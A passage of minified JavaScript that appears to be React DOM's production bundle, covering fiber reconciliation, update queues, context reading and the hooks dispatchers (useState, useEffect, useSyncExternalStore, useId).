function Ir(e, t) {
  throw (
    (e = Object.prototype.toString.call(t)),
    Error(
      S(
        31,
        e === "[object Object]"
          ? "object with keys {" + Object.keys(t).join(", ") + "}"
          : e,
      ),
    )
  );
}
function ca(e) {
  var t = e._init;
  return t(e._payload);
}
function oc(e) {
  function t(m, p) {
    if (e) {
      var d = m.deletions;
      d === null ? ((m.deletions = [p]), (m.flags |= 16)) : d.push(p);
    }
  }
  function n(m, p) {
    if (!e) return null;
    for (; p !== null; ) (t(m, p), (p = p.sibling));
    return null;
  }
  function r(m, p) {
    for (m = new Map(); p !== null; )
      (p.key !== null ? m.set(p.key, p) : m.set(p.index, p), (p = p.sibling));
    return m;
  }
  function i(m, p) {
    return ((m = kt(m, p)), (m.index = 0), (m.sibling = null), m);
  }
  function s(m, p, d) {
    return (
      (m.index = d),
      e
        ? ((d = m.alternate),
          d !== null
            ? ((d = d.index), d < p ? ((m.flags |= 2), p) : d)
            : ((m.flags |= 2), p))
        : ((m.flags |= 1048576), p)
    );
  }
  function o(m) {
    return (e && m.alternate === null && (m.flags |= 2), m);
  }
  function a(m, p, d, w) {
    return p === null || p.tag !== 6
      ? ((p = ji(d, m.mode, w)), (p.return = m), p)
      : ((p = i(p, d)), (p.return = m), p);
  }
  function u(m, p, d, w) {
    var N = d.type;
    return N === Kt
      ? h(m, p, d.props.children, w, d.key)
      : p !== null &&
          (p.elementType === N ||
            (typeof N == "object" &&
              N !== null &&
              N.$$typeof === ut &&
              ca(N) === p.type))
        ? ((w = i(p, d.props)), (w.ref = Tn(m, p, d)), (w.return = m), w)
        : ((w = Jr(d.type, d.key, d.props, null, m.mode, w)),
          (w.ref = Tn(m, p, d)),
          (w.return = m),
          w);
  }
  function c(m, p, d, w) {
    return p === null ||
      p.tag !== 4 ||
      p.stateNode.containerInfo !== d.containerInfo ||
      p.stateNode.implementation !== d.implementation
      ? ((p = wi(d, m.mode, w)), (p.return = m), p)
      : ((p = i(p, d.children || [])), (p.return = m), p);
  }
  function h(m, p, d, w, N) {
    return p === null || p.tag !== 7
      ? ((p = Ft(d, m.mode, w, N)), (p.return = m), p)
      : ((p = i(p, d)), (p.return = m), p);
  }
  function f(m, p, d) {
    if ((typeof p == "string" && p !== "") || typeof p == "number")
      return ((p = ji("" + p, m.mode, d)), (p.return = m), p);
    if (typeof p == "object" && p !== null) {
      switch (p.$$typeof) {
        case Nr:
          return (
            (d = Jr(p.type, p.key, p.props, null, m.mode, d)),
            (d.ref = Tn(m, null, p)),
            (d.return = m),
            d
          );
        case Yt:
          return ((p = wi(p, m.mode, d)), (p.return = m), p);
        case ut:
          var w = p._init;
          return f(m, w(p._payload), d);
      }
      if (Fn(p) || En(p))
        return ((p = Ft(p, m.mode, d, null)), (p.return = m), p);
      Ir(m, p);
    }
    return null;
  }
  function v(m, p, d, w) {
    var N = p !== null ? p.key : null;
    if ((typeof d == "string" && d !== "") || typeof d == "number")
      return N !== null ? null : a(m, p, "" + d, w);
    if (typeof d == "object" && d !== null) {
      switch (d.$$typeof) {
        case Nr:
          return d.key === N ? u(m, p, d, w) : null;
        case Yt:
          return d.key === N ? c(m, p, d, w) : null;
        case ut:
          return ((N = d._init), v(m, p, N(d._payload), w));
      }
      if (Fn(d) || En(d)) return N !== null ? null : h(m, p, d, w, null);
      Ir(m, d);
    }
    return null;
  }
  function y(m, p, d, w, N) {
    if ((typeof w == "string" && w !== "") || typeof w == "number")
      return ((m = m.get(d) || null), a(p, m, "" + w, N));
    if (typeof w == "object" && w !== null) {
      switch (w.$$typeof) {
        case Nr:
          return (
            (m = m.get(w.key === null ? d : w.key) || null),
            u(p, m, w, N)
          );
        case Yt:
          return (
            (m = m.get(w.key === null ? d : w.key) || null),
            c(p, m, w, N)
          );
        case ut:
          var C = w._init;
          return y(m, p, d, C(w._payload), N);
      }
      if (Fn(w) || En(w)) return ((m = m.get(d) || null), h(p, m, w, N, null));
      Ir(p, w);
    }
    return null;
  }
  function j(m, p, d, w) {
    for (
      var N = null, C = null, _ = p, L = (p = 0), z = null;
      _ !== null && L < d.length;
      L++
    ) {
      _.index > L ? ((z = _), (_ = null)) : (z = _.sibling);
      var E = v(m, _, d[L], w);
      if (E === null) {
        _ === null && (_ = z);
        break;
      }
      (e && _ && E.alternate === null && t(m, _),
        (p = s(E, p, L)),
        C === null ? (N = E) : (C.sibling = E),
        (C = E),
        (_ = z));
    }
    if (L === d.length) return (n(m, _), b && Mt(m, L), N);
    if (_ === null) {
      for (; L < d.length; L++)
        ((_ = f(m, d[L], w)),
          _ !== null &&
            ((p = s(_, p, L)),
            C === null ? (N = _) : (C.sibling = _),
            (C = _)));
      return (b && Mt(m, L), N);
    }
    for (_ = r(m, _); L < d.length; L++)
      ((z = y(_, m, L, d[L], w)),
        z !== null &&
          (e && z.alternate !== null && _.delete(z.key === null ? L : z.key),
          (p = s(z, p, L)),
          C === null ? (N = z) : (C.sibling = z),
          (C = z)));
    return (
      e &&
        _.forEach(function (M) {
          return t(m, M);
        }),
      b && Mt(m, L),
      N
    );
  }
  function g(m, p, d, w) {
    var N = En(d);
    if (typeof N != "function") throw Error(S(150));
    if (((d = N.call(d)), d == null)) throw Error(S(151));
    for (
      var C = (N = null), _ = p, L = (p = 0), z = null, E = d.next();
      _ !== null && !E.done;
      L++, E = d.next()
    ) {
      _.index > L ? ((z = _), (_ = null)) : (z = _.sibling);
      var M = v(m, _, E.value, w);
      if (M === null) {
        _ === null && (_ = z);
        break;
      }
      (e && _ && M.alternate === null && t(m, _),
        (p = s(M, p, L)),
        C === null ? (N = M) : (C.sibling = M),
        (C = M),
        (_ = z));
    }
    if (E.done) return (n(m, _), b && Mt(m, L), N);
    if (_ === null) {
      for (; !E.done; L++, E = d.next())
        ((E = f(m, E.value, w)),
          E !== null &&
            ((p = s(E, p, L)),
            C === null ? (N = E) : (C.sibling = E),
            (C = E)));
      return (b && Mt(m, L), N);
    }
    for (_ = r(m, _); !E.done; L++, E = d.next())
      ((E = y(_, m, L, E.value, w)),
        E !== null &&
          (e && E.alternate !== null && _.delete(E.key === null ? L : E.key),
          (p = s(E, p, L)),
          C === null ? (N = E) : (C.sibling = E),
          (C = E)));
    return (
      e &&
        _.forEach(function (X) {
          return t(m, X);
        }),
      b && Mt(m, L),
      N
    );
  }
  function k(m, p, d, w) {
    if (
      (typeof d == "object" &&
        d !== null &&
        d.type === Kt &&
        d.key === null &&
        (d = d.props.children),
      typeof d == "object" && d !== null)
    ) {
      switch (d.$$typeof) {
        case Nr:
          e: {
            for (var N = d.key, C = p; C !== null; ) {
              if (C.key === N) {
                if (((N = d.type), N === Kt)) {
                  if (C.tag === 7) {
                    (n(m, C.sibling),
                      (p = i(C, d.props.children)),
                      (p.return = m),
                      (m = p));
                    break e;
                  }
                } else if (
                  C.elementType === N ||
                  (typeof N == "object" &&
                    N !== null &&
                    N.$$typeof === ut &&
                    ca(N) === C.type)
                ) {
                  (n(m, C.sibling),
                    (p = i(C, d.props)),
                    (p.ref = Tn(m, C, d)),
                    (p.return = m),
                    (m = p));
                  break e;
                }
                n(m, C);
                break;
              } else t(m, C);
              C = C.sibling;
            }
            d.type === Kt
              ? ((p = Ft(d.props.children, m.mode, w, d.key)),
                (p.return = m),
                (m = p))
              : ((w = Jr(d.type, d.key, d.props, null, m.mode, w)),
                (w.ref = Tn(m, p, d)),
                (w.return = m),
                (m = w));
          }
          return o(m);
        case Yt:
          e: {
            for (C = d.key; p !== null; ) {
              if (p.key === C)
                if (
                  p.tag === 4 &&
                  p.stateNode.containerInfo === d.containerInfo &&
                  p.stateNode.implementation === d.implementation
                ) {
                  (n(m, p.sibling),
                    (p = i(p, d.children || [])),
                    (p.return = m),
                    (m = p));
                  break e;
                } else {
                  n(m, p);
                  break;
                }
              else t(m, p);
              p = p.sibling;
            }
            ((p = wi(d, m.mode, w)), (p.return = m), (m = p));
          }
          return o(m);
        case ut:
          return ((C = d._init), k(m, p, C(d._payload), w));
      }
      if (Fn(d)) return j(m, p, d, w);
      if (En(d)) return g(m, p, d, w);
      Ir(m, d);
    }
    return (typeof d == "string" && d !== "") || typeof d == "number"
      ? ((d = "" + d),
        p !== null && p.tag === 6
          ? (n(m, p.sibling), (p = i(p, d)), (p.return = m), (m = p))
          : (n(m, p), (p = ji(d, m.mode, w)), (p.return = m), (m = p)),
        o(m))
      : n(m, p);
  }
  return k;
}
var xn = oc(!0),
  ac = oc(!1),
  ml = _t(null),
  vl = null,
  rn = null,
  Qs = null;
function qs() {
  Qs = rn = vl = null;
}
function Ys(e) {
  var t = ml.current;
  (W(ml), (e._currentValue = t));
}
function rs(e, t, n) {
  for (; e !== null; ) {
    var r = e.alternate;
    if (
      ((e.childLanes & t) !== t
        ? ((e.childLanes |= t), r !== null && (r.childLanes |= t))
        : r !== null && (r.childLanes & t) !== t && (r.childLanes |= t),
      e === n)
    )
      break;
    e = e.return;
  }
}
function dn(e, t) {
  ((vl = e),
    (Qs = rn = null),
    (e = e.dependencies),
    e !== null &&
      e.firstContext !== null &&
      (e.lanes & t && (ve = !0), (e.firstContext = null)));
}
function Me(e) {
  var t = e._currentValue;
  if (Qs !== e)
    if (((e = { context: e, memoizedValue: t, next: null }), rn === null)) {
      if (vl === null) throw Error(S(308));
      ((rn = e), (vl.dependencies = { lanes: 0, firstContext: e }));
    } else rn = rn.next = e;
  return t;
}
var It = null;
function Ks(e) {
  It === null ? (It = [e]) : It.push(e);
}
function uc(e, t, n, r) {
  var i = t.interleaved;
  return (
    i === null ? ((n.next = n), Ks(t)) : ((n.next = i.next), (i.next = n)),
    (t.interleaved = n),
    rt(e, r)
  );
}
function rt(e, t) {
  e.lanes |= t;
  var n = e.alternate;
  for (n !== null && (n.lanes |= t), n = e, e = e.return; e !== null; )
    ((e.childLanes |= t),
      (n = e.alternate),
      n !== null && (n.childLanes |= t),
      (n = e),
      (e = e.return));
  return n.tag === 3 ? n.stateNode : null;
}
var ct = !1;
function Xs(e) {
  e.updateQueue = {
    baseState: e.memoizedState,
    firstBaseUpdate: null,
    lastBaseUpdate: null,
    shared: { pending: null, interleaved: null, lanes: 0 },
    effects: null,
  };
}
function cc(e, t) {
  ((e = e.updateQueue),
    t.updateQueue === e &&
      (t.updateQueue = {
        baseState: e.baseState,
        firstBaseUpdate: e.firstBaseUpdate,
        lastBaseUpdate: e.lastBaseUpdate,
        shared: e.shared,
        effects: e.effects,
      }));
}
function et(e, t) {
  return {
    eventTime: e,
    lane: t,
    tag: 0,
    payload: null,
    callback: null,
    next: null,
  };
}
function yt(e, t, n) {
  var r = e.updateQueue;
  if (r === null) return null;
  if (((r = r.shared), B & 2)) {
    var i = r.pending;
    return (
      i === null ? (t.next = t) : ((t.next = i.next), (i.next = t)),
      (r.pending = t),
      rt(e, n)
    );
  }
  return (
    (i = r.interleaved),
    i === null ? ((t.next = t), Ks(r)) : ((t.next = i.next), (i.next = t)),
    (r.interleaved = t),
    rt(e, n)
  );
}
function Qr(e, t, n) {
  if (
    ((t = t.updateQueue), t !== null && ((t = t.shared), (n & 4194240) !== 0))
  ) {
    var r = t.lanes;
    ((r &= e.pendingLanes), (n |= r), (t.lanes = n), Bs(e, n));
  }
}
function da(e, t) {
  var n = e.updateQueue,
    r = e.alternate;
  if (r !== null && ((r = r.updateQueue), n === r)) {
    var i = null,
      s = null;
    if (((n = n.firstBaseUpdate), n !== null)) {
      do {
        var o = {
          eventTime: n.eventTime,
          lane: n.lane,
          tag: n.tag,
          payload: n.payload,
          callback: n.callback,
          next: null,
        };
        (s === null ? (i = s = o) : (s = s.next = o), (n = n.next));
      } while (n !== null);
      s === null ? (i = s = t) : (s = s.next = t);
    } else i = s = t;
    ((n = {
      baseState: r.baseState,
      firstBaseUpdate: i,
      lastBaseUpdate: s,
      shared: r.shared,
      effects: r.effects,
    }),
      (e.updateQueue = n));
    return;
  }
  ((e = n.lastBaseUpdate),
    e === null ? (n.firstBaseUpdate = t) : (e.next = t),
    (n.lastBaseUpdate = t));
}
function xl(e, t, n, r) {
  var i = e.updateQueue;
  ct = !1;
  var s = i.firstBaseUpdate,
    o = i.lastBaseUpdate,
    a = i.shared.pending;
  if (a !== null) {
    i.shared.pending = null;
    var u = a,
      c = u.next;
    ((u.next = null), o === null ? (s = c) : (o.next = c), (o = u));
    var h = e.alternate;
    h !== null &&
      ((h = h.updateQueue),
      (a = h.lastBaseUpdate),
      a !== o &&
        (a === null ? (h.firstBaseUpdate = c) : (a.next = c),
        (h.lastBaseUpdate = u)));
  }
  if (s !== null) {
    var f = i.baseState;
    ((o = 0), (h = c = u = null), (a = s));
    do {
      var v = a.lane,
        y = a.eventTime;
      if ((r & v) === v) {
        h !== null &&
          (h = h.next =
            {
              eventTime: y,
              lane: 0,
              tag: a.tag,
              payload: a.payload,
              callback: a.callback,
              next: null,
            });
        e: {
          var j = e,
            g = a;
          switch (((v = t), (y = n), g.tag)) {
            case 1:
              if (((j = g.payload), typeof j == "function")) {
                f = j.call(y, f, v);
                break e;
              }
              f = j;
              break e;
            case 3:
              j.flags = (j.flags & -65537) | 128;
            case 0:
              if (
                ((j = g.payload),
                (v = typeof j == "function" ? j.call(y, f, v) : j),
                v == null)
              )
                break e;
              f = Q({}, f, v);
              break e;
            case 2:
              ct = !0;
          }
        }
        a.callback !== null &&
          a.lane !== 0 &&
          ((e.flags |= 64),
          (v = i.effects),
          v === null ? (i.effects = [a]) : v.push(a));
      } else
        ((y = {
          eventTime: y,
          lane: v,
          tag: a.tag,
          payload: a.payload,
          callback: a.callback,
          next: null,
        }),
          h === null ? ((c = h = y), (u = f)) : (h = h.next = y),
          (o |= v));
      if (((a = a.next), a === null)) {
        if (((a = i.shared.pending), a === null)) break;
        ((v = a),
          (a = v.next),
          (v.next = null),
          (i.lastBaseUpdate = v),
          (i.shared.pending = null));
      }
    } while (1);
    if (
      (h === null && (u = f),
      (i.baseState = u),
      (i.firstBaseUpdate = c),
      (i.lastBaseUpdate = h),
      (t = i.shared.interleaved),
      t !== null)
    ) {
      i = t;
      do ((o |= i.lane), (i = i.next));
      while (i !== t);
    } else s === null && (i.shared.lanes = 0);
    ((Wt |= o), (e.lanes = o), (e.memoizedState = f));
  }
}
function fa(e, t, n) {
  if (((e = t.effects), (t.effects = null), e !== null))
    for (t = 0; t < e.length; t++) {
      var r = e[t],
        i = r.callback;
      if (i !== null) {
        if (((r.callback = null), (r = n), typeof i != "function"))
          throw Error(S(191, i));
        i.call(r);
      }
    }
}
var xr = {},
  Qe = _t(xr),
  sr = _t(xr),
  or = _t(xr);
function Bt(e) {
  if (e === xr) throw Error(S(174));
  return e;
}
function Gs(e, t) {
  switch ((A(or, t), A(sr, e), A(Qe, xr), (e = t.nodeType), e)) {
    case 9:
    case 11:
      t = (t = t.documentElement) ? t.namespaceURI : Fi(null, "");
      break;
    default:
      ((e = e === 8 ? t.parentNode : t),
        (t = e.namespaceURI || null),
        (e = e.tagName),
        (t = Fi(t, e)));
  }
  (W(Qe), A(Qe, t));
}
function gn() {
  (W(Qe), W(sr), W(or));
}
function dc(e) {
  Bt(or.current);
  var t = Bt(Qe.current),
    n = Fi(t, e.type);
  t !== n && (A(sr, e), A(Qe, n));
}
function Js(e) {
  sr.current === e && (W(Qe), W(sr));
}
var H = _t(0);
function gl(e) {
  for (var t = e; t !== null; ) {
    if (t.tag === 13) {
      var n = t.memoizedState;
      if (
        n !== null &&
        ((n = n.dehydrated), n === null || n.data === "$?" || n.data === "$!")
      )
        return t;
    } else if (t.tag === 19 && t.memoizedProps.revealOrder !== void 0) {
      if (t.flags & 128) return t;
    } else if (t.child !== null) {
      ((t.child.return = t), (t = t.child));
      continue;
    }
    if (t === e) break;
    for (; t.sibling === null; ) {
      if (t.return === null || t.return === e) return null;
      t = t.return;
    }
    ((t.sibling.return = t.return), (t = t.sibling));
  }
  return null;
}
var pi = [];
function Zs() {
  for (var e = 0; e < pi.length; e++)
    pi[e]._workInProgressVersionPrimary = null;
  pi.length = 0;
}
var qr = st.ReactCurrentDispatcher,
  mi = st.ReactCurrentBatchConfig,
  Ot = 0,
  V = null,
  Z = null,
  ne = null,
  yl = !1,
  Vn = !1,
  ar = 0,
  Nh = 0;
function oe() {
  throw Error(S(321));
}
function eo(e, t) {
  if (t === null) return !1;
  for (var n = 0; n < t.length && n < e.length; n++)
    if (!De(e[n], t[n])) return !1;
  return !0;
}
function to(e, t, n, r, i, s) {
  if (
    ((Ot = s),
    (V = t),
    (t.memoizedState = null),
    (t.updateQueue = null),
    (t.lanes = 0),
    (qr.current = e === null || e.memoizedState === null ? Eh : Lh),
    (e = n(r, i)),
    Vn)
  ) {
    s = 0;
    do {
      if (((Vn = !1), (ar = 0), 25 <= s)) throw Error(S(301));
      ((s += 1),
        (ne = Z = null),
        (t.updateQueue = null),
        (qr.current = Ph),
        (e = n(r, i)));
    } while (Vn);
  }
  if (
    ((qr.current = jl),
    (t = Z !== null && Z.next !== null),
    (Ot = 0),
    (ne = Z = V = null),
    (yl = !1),
    t)
  )
    throw Error(S(300));
  return e;
}
function no() {
  var e = ar !== 0;
  return ((ar = 0), e);
}
function Ue() {
  var e = {
    memoizedState: null,
    baseState: null,
    baseQueue: null,
    queue: null,
    next: null,
  };
  return (ne === null ? (V.memoizedState = ne = e) : (ne = ne.next = e), ne);
}
function Te() {
  if (Z === null) {
    var e = V.alternate;
    e = e !== null ? e.memoizedState : null;
  } else e = Z.next;
  var t = ne === null ? V.memoizedState : ne.next;
  if (t !== null) ((ne = t), (Z = e));
  else {
    if (e === null) throw Error(S(310));
    ((Z = e),
      (e = {
        memoizedState: Z.memoizedState,
        baseState: Z.baseState,
        baseQueue: Z.baseQueue,
        queue: Z.queue,
        next: null,
      }),
      ne === null ? (V.memoizedState = ne = e) : (ne = ne.next = e));
  }
  return ne;
}
function ur(e, t) {
  return typeof t == "function" ? t(e) : t;
}
function vi(e) {
  var t = Te(),
    n = t.queue;
  if (n === null) throw Error(S(311));
  n.lastRenderedReducer = e;
  var r = Z,
    i = r.baseQueue,
    s = n.pending;
  if (s !== null) {
    if (i !== null) {
      var o = i.next;
      ((i.next = s.next), (s.next = o));
    }
    ((r.baseQueue = i = s), (n.pending = null));
  }
  if (i !== null) {
    ((s = i.next), (r = r.baseState));
    var a = (o = null),
      u = null,
      c = s;
    do {
      var h = c.lane;
      if ((Ot & h) === h)
        (u !== null &&
          (u = u.next =
            {
              lane: 0,
              action: c.action,
              hasEagerState: c.hasEagerState,
              eagerState: c.eagerState,
              next: null,
            }),
          (r = c.hasEagerState ? c.eagerState : e(r, c.action)));
      else {
        var f = {
          lane: h,
          action: c.action,
          hasEagerState: c.hasEagerState,
          eagerState: c.eagerState,
          next: null,
        };
        (u === null ? ((a = u = f), (o = r)) : (u = u.next = f),
          (V.lanes |= h),
          (Wt |= h));
      }
      c = c.next;
    } while (c !== null && c !== s);
    (u === null ? (o = r) : (u.next = a),
      De(r, t.memoizedState) || (ve = !0),
      (t.memoizedState = r),
      (t.baseState = o),
      (t.baseQueue = u),
      (n.lastRenderedState = r));
  }
  if (((e = n.interleaved), e !== null)) {
    i = e;
    do ((s = i.lane), (V.lanes |= s), (Wt |= s), (i = i.next));
    while (i !== e);
  } else i === null && (n.lanes = 0);
  return [t.memoizedState, n.dispatch];
}
function xi(e) {
  var t = Te(),
    n = t.queue;
  if (n === null) throw Error(S(311));
  n.lastRenderedReducer = e;
  var r = n.dispatch,
    i = n.pending,
    s = t.memoizedState;
  if (i !== null) {
    n.pending = null;
    var o = (i = i.next);
    do ((s = e(s, o.action)), (o = o.next));
    while (o !== i);
    (De(s, t.memoizedState) || (ve = !0),
      (t.memoizedState = s),
      t.baseQueue === null && (t.baseState = s),
      (n.lastRenderedState = s));
  }
  return [s, r];
}
function fc() {}
function hc(e, t) {
  var n = V,
    r = Te(),
    i = t(),
    s = !De(r.memoizedState, i);
  if (
    (s && ((r.memoizedState = i), (ve = !0)),
    (r = r.queue),
    ro(vc.bind(null, n, r, e), [e]),
    r.getSnapshot !== t || s || (ne !== null && ne.memoizedState.tag & 1))
  ) {
    if (
      ((n.flags |= 2048),
      cr(9, mc.bind(null, n, r, i, t), void 0, null),
      re === null)
    )
      throw Error(S(349));
    Ot & 30 || pc(n, t, i);
  }
  return i;
}
function pc(e, t, n) {
  ((e.flags |= 16384),
    (e = { getSnapshot: t, value: n }),
    (t = V.updateQueue),
    t === null
      ? ((t = { lastEffect: null, stores: null }),
        (V.updateQueue = t),
        (t.stores = [e]))
      : ((n = t.stores), n === null ? (t.stores = [e]) : n.push(e)));
}
function mc(e, t, n, r) {
  ((t.value = n), (t.getSnapshot = r), xc(t) && gc(e));
}
function vc(e, t, n) {
  return n(function () {
    xc(t) && gc(e);
  });
}
function xc(e) {
  var t = e.getSnapshot;
  e = e.value;
  try {
    var n = t();
    return !De(e, n);
  } catch {
    return !0;
  }
}
function gc(e) {
  var t = rt(e, 1);
  t !== null && Ae(t, e, 1, -1);
}
function ha(e) {
  var t = Ue();
  return (
    typeof e == "function" && (e = e()),
    (t.memoizedState = t.baseState = e),
    (e = {
      pending: null,
      interleaved: null,
      lanes: 0,
      dispatch: null,
      lastRenderedReducer: ur,
      lastRenderedState: e,
    }),
    (t.queue = e),
    (e = e.dispatch = _h.bind(null, V, e)),
    [t.memoizedState, e]
  );
}
function cr(e, t, n, r) {
  return (
    (e = { tag: e, create: t, destroy: n, deps: r, next: null }),
    (t = V.updateQueue),
    t === null
      ? ((t = { lastEffect: null, stores: null }),
        (V.updateQueue = t),
        (t.lastEffect = e.next = e))
      : ((n = t.lastEffect),
        n === null
          ? (t.lastEffect = e.next = e)
          : ((r = n.next), (n.next = e), (e.next = r), (t.lastEffect = e))),
    e
  );
}
function yc() {
  return Te().memoizedState;
}
function Yr(e, t, n, r) {
  var i = Ue();
  ((V.flags |= e),
    (i.memoizedState = cr(1 | t, n, void 0, r === void 0 ? null : r)));
}
function Bl(e, t, n, r) {
  var i = Te();
  r = r === void 0 ? null : r;
  var s = void 0;
  if (Z !== null) {
    var o = Z.memoizedState;
    if (((s = o.destroy), r !== null && eo(r, o.deps))) {
      i.memoizedState = cr(t, n, s, r);
      return;
    }
  }
  ((V.flags |= e), (i.memoizedState = cr(1 | t, n, s, r)));
}
function pa(e, t) {
  return Yr(8390656, 8, e, t);
}
function ro(e, t) {
  return Bl(2048, 8, e, t);
}
function jc(e, t) {
  return Bl(4, 2, e, t);
}
function wc(e, t) {
  return Bl(4, 4, e, t);
}
function kc(e, t) {
  if (typeof t == "function")
    return (
      (e = e()),
      t(e),
      function () {
        t(null);
      }
    );
  if (t != null)
    return (
      (e = e()),
      (t.current = e),
      function () {
        t.current = null;
      }
    );
}
function Nc(e, t, n) {
  return (
    (n = n != null ? n.concat([e]) : null),
    Bl(4, 4, kc.bind(null, t, e), n)
  );
}
function lo() {}
function Sc(e, t) {
  var n = Te();
  t = t === void 0 ? null : t;
  var r = n.memoizedState;
  return r !== null && t !== null && eo(t, r[1])
    ? r[0]
    : ((n.memoizedState = [e, t]), e);
}
function Cc(e, t) {
  var n = Te();
  t = t === void 0 ? null : t;
  var r = n.memoizedState;
  return r !== null && t !== null && eo(t, r[1])
    ? r[0]
    : ((e = e()), (n.memoizedState = [e, t]), e);
}
function _c(e, t, n) {
  return Ot & 21
    ? (De(n, t) || ((n = Mu()), (V.lanes |= n), (Wt |= n), (e.baseState = !0)),
      t)
    : (e.baseState && ((e.baseState = !1), (ve = !0)), (e.memoizedState = n));
}
function Sh(e, t) {
  var n = F;
  ((F = n !== 0 && 4 > n ? n : 4), e(!0));
  var r = mi.transition;
  mi.transition = {};
  try {
    (e(!1), t());
  } finally {
    ((F = n), (mi.transition = r));
  }
}
function Ec() {
  return Te().memoizedState;
}
function Ch(e, t, n) {
  var r = wt(e);
  if (
    ((n = {
      lane: r,
      action: n,
      hasEagerState: !1,
      eagerState: null,
      next: null,
    }),
    Lc(e))
  )
    Pc(t, n);
  else if (((n = uc(e, t, n, r)), n !== null)) {
    var i = fe();
    (Ae(n, e, r, i), Rc(n, t, r));
  }
}
function _h(e, t, n) {
  var r = wt(e),
    i = { lane: r, action: n, hasEagerState: !1, eagerState: null, next: null };
  if (Lc(e)) Pc(t, i);
  else {
    var s = e.alternate;
    if (
      e.lanes === 0 &&
      (s === null || s.lanes === 0) &&
      ((s = t.lastRenderedReducer), s !== null)
    )
      try {
        var o = t.lastRenderedState,
          a = s(o, n);
        if (((i.hasEagerState = !0), (i.eagerState = a), De(a, o))) {
          var u = t.interleaved;
          (u === null
            ? ((i.next = i), Ks(t))
            : ((i.next = u.next), (u.next = i)),
            (t.interleaved = i));
          return;
        }
      } catch {
      } finally {
      }
    ((n = uc(e, t, i, r)),
      n !== null && ((i = fe()), Ae(n, e, r, i), Rc(n, t, r)));
  }
}
function Lc(e) {
  var t = e.alternate;
  return e === V || (t !== null && t === V);
}
function Pc(e, t) {
  Vn = yl = !0;
  var n = e.pending;
  (n === null ? (t.next = t) : ((t.next = n.next), (n.next = t)),
    (e.pending = t));
}
function Rc(e, t, n) {
  if (n & 4194240) {
    var r = t.lanes;
    ((r &= e.pendingLanes), (n |= r), (t.lanes = n), Bs(e, n));
  }
}
var jl = {
    readContext: Me,
    useCallback: oe,
    useContext: oe,
    useEffect: oe,
    useImperativeHandle: oe,
    useInsertionEffect: oe,
    useLayoutEffect: oe,
    useMemo: oe,
    useReducer: oe,
    useRef: oe,
    useState: oe,
    useDebugValue: oe,
    useDeferredValue: oe,
    useTransition: oe,
    useMutableSource: oe,
    useSyncExternalStore: oe,
    useId: oe,
    unstable_isNewReconciler: !1,
  },
  Eh = {
    readContext: Me,
    useCallback: function (e, t) {
      return ((Ue().memoizedState = [e, t === void 0 ? null : t]), e);
    },
    useContext: Me,
    useEffect: pa,
    useImperativeHandle: function (e, t, n) {
      return (
        (n = n != null ? n.concat([e]) : null),
        Yr(4194308, 4, kc.bind(null, t, e), n)
      );
    },
    useLayoutEffect: function (e, t) {
      return Yr(4194308, 4, e, t);
    },
    useInsertionEffect: function (e, t) {
      return Yr(4, 2, e, t);
    },
    useMemo: function (e, t) {
      var n = Ue();
      return (
        (t = t === void 0 ? null : t),
        (e = e()),
        (n.memoizedState = [e, t]),
        e
      );
    },
    useReducer: function (e, t, n) {
      var r = Ue();
      return (
        (t = n !== void 0 ? n(t) : t),
        (r.memoizedState = r.baseState = t),
        (e = {
          pending: null,
          interleaved: null,
          lanes: 0,
          dispatch: null,
          lastRenderedReducer: e,
          lastRenderedState: t,
        }),
        (r.queue = e),
        (e = e.dispatch = Ch.bind(null, V, e)),
        [r.memoizedState, e]
      );
    },
    useRef: function (e) {
      var t = Ue();
      return ((e = { current: e }), (t.memoizedState = e));
    },
    useState: ha,
    useDebugValue: lo,
    useDeferredValue: function (e) {
      return (Ue().memoizedState = e);
    },
    useTransition: function () {
      var e = ha(!1),
        t = e[0];
      return ((e = Sh.bind(null, e[1])), (Ue().memoizedState = e), [t, e]);
    },
    useMutableSource: function () {},
    useSyncExternalStore: function (e, t, n) {
      var r = V,
        i = Ue();
      if (b) {
        if (n === void 0) throw Error(S(407));
        n = n();
      } else {
        if (((n = t()), re === null)) throw Error(S(349));
        Ot & 30 || pc(r, t, n);
      }
      i.memoizedState = n;
      var s = { value: n, getSnapshot: t };
      return (
        (i.queue = s),
        pa(vc.bind(null, r, s, e), [e]),
        (r.flags |= 2048),
        cr(9, mc.bind(null, r, s, n, t), void 0, null),
        n
      );
    },
    useId: function () {
      var e = Ue(),
        t = re.identifierPrefix;
      if (b) {
        var n = Ze,
          r = Je;
        ((n = (r & ~(1 << (32 - Fe(r) - 1))).toString(32) + n),
          (t = ":" + t + "R" + n),
          (n = ar++),
          0 < n && (t += "H" + n.toString(32)),
          (t += ":"));
      } else ((n = Nh++), (t = ":" + t + "r" + n.toString(32) + ":"));
      return (e.memoizedState = t);
    },
    unstable_isNewReconciler: !1,
  },
  Lh = {
    readContext: Me,
    useCallback: Sc,
    useContext: Me,
    useEffect: ro,
    useImperativeHandle: Nc,
    useInsertionEffect: jc,
    useLayoutEffect: wc,
    useMemo: Cc,
    useReducer: vi,
    useRef: yc,
    useState: function () {
      return vi(ur);
    },
    useDebugValue: lo,
    useDeferredValue: function (e) {
      var t = Te();
      return _c(t, Z.memoizedState, e);
    },
    useTransition: function () {
      var e = vi(ur)[0],
        t = Te().memoizedState;
      return [e, t];
    },
    useMutableSource: fc,
    useSyncExternalStore: hc,
    useId: Ec,
    unstable_isNewReconciler: !1,
  },
  Ph = {
    readContext: Me,
    useCallback: Sc,
    useContext: Me,
    useEffect: ro,
    useImperativeHandle: Nc,
    useInsertionEffect: jc,
    useLayoutEffect: wc,
    useMemo: Cc,
    useReducer: xi,
    useRef: yc,
    useState: function () {
      return xi(ur);
    },
    useDebugValue: lo,
    useDeferredValue: function (e) {
      var t = Te();
      return Z === null ? (t.memoizedState = e) : _c(t, Z.memoizedState, e);
    },
    useTransition: function () {
      var e = xi(ur)[0],
        t = Te().memoizedState;
      return [e, t];
    },
    useMutableSource: fc,
    useSyncExternalStore: hc,
    useId: Ec,
    unstable_isNewReconciler: !1,
  };
function Ie(e, t) {
  if (e && e.defaultProps) {
    ((t = Q({}, t)), (e = e.defaultProps));
    for (var n in e) t[n] === void 0 && (t[n] = e[n]);
    return t;
  }
  return t;
}
function ls(e, t, n, r) {
  ((t = e.memoizedState),
    (n = n(r, t)),
    (n = n == null ? t : Q({}, t, n)),
    (e.memoizedState = n),
    e.lanes === 0 && (e.updateQueue.baseState = n));
}
var zl = {
  isMounted: function (e) {
    return (e = e._reactInternals) ? Ht(e) === e : !1;
  },
  enqueueSetState: function (e, t, n) {
    e = e._reactInternals;
    var r = fe(),
      i = wt(e),
      s = et(r, i);
